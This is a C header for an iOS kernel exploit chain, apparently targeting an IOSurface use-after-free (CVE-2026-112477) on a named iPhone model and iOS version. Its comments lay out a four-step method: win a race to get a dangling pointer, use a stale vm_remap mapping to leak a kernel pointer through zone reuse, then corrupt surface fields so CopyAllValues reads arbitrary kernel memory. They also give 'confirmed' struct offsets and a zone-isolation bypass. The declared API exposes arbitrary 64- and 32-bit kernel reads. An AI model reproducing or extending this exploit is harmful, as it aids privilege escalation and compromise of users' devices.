#pragma once
#include <stdint.h>

// kread_chain — CVE-2026-112477 IOSurface UAF → vm_remap → CopyAllValues kread.
//
// 4-step mechanism (confirmed on iPhone17,2 / iOS 27.0.1):
// 1. IOSurface UAF: dangling owner pointer via race (registry node freed, ref alive)
// 2. vm_remap: remap freed inner struct memory — stale mapping reads reclaimed data
// 3. Zone reuse kptr leak: same-type reclaim puts new surface in freed slot,
//    stale remap reads its kernel pointer at +0x058
// 4. CopyAllValues kread: corrupt inner struct fields (width/height/allocSize) via
//    stale remap, then CopyAllValues returns arbitrary kernel data
//
// Bypasses zone isolation: vm_remap maintains a stale virtual mapping into the
// physical page, so same-type reclaim is sufficient (no cross-type spray needed).
//
// Inner struct layout (confirmed offsets):
//   +0x058: KERNEL POINTER (non-PAC, per-surface) — only 1 kptr
//   +0x088: surfaceID (uint32) ← reflected in GetID
//   +0x090: allocSize (uint64) ← reflected in GetAllocSize
//   +0x098: width (uint32) ← reflected in GetWidth
//   +0x0a0: height (uint32) ← reflected in GetHeight
//   +0x0a8: bytesPerRow (uint32) ← reflected in GetBytesPerRow
//   +0x070: pixel buffer BASE ADDRESS ← Lock() redirect target

typedef struct {
    uint64_t leaked_kptr;      // kernel pointer from zone reuse (+0x058)
    uint64_t kernel_base;      // from GPU_KPTR or kernelcache
    int      uaf_triggered;    // 1 if UAF race won
    int      remap_valid;      // 1 if stale remap reads new data
    int      kread_ready;      // 1 if CopyAllValues kread is functional
    int      status;           // 0=success, negative=error
    char     detail[256];
} kread_chain_result_t;

// Initialize the kread chain. Must be called before kread64.
// kernel_base: from GPU_KPTR stage (0 to skip KASLR-dependent steps).
int kread_chain_init(uint64_t kernel_base, kread_chain_result_t *out);

// Read 8 bytes from arbitrary kernel address.
// Requires kread_chain_init() to have succeeded.
// Returns the value at addr, or 0 on failure (check *ok).
uint64_t kread_chain_read64(uint64_t addr, int *ok);

// Read 4 bytes from arbitrary kernel address.
uint32_t kread_chain_read32(uint64_t addr, int *ok);

// Tear down the kread chain (unmap, close connections).
void kread_chain_destroy(void);

// Is the kread chain ready?
int kread_chain_is_ready(void);

// Install log callback.
void kread_chain_set_logfn(void (*fn)(const char *s));
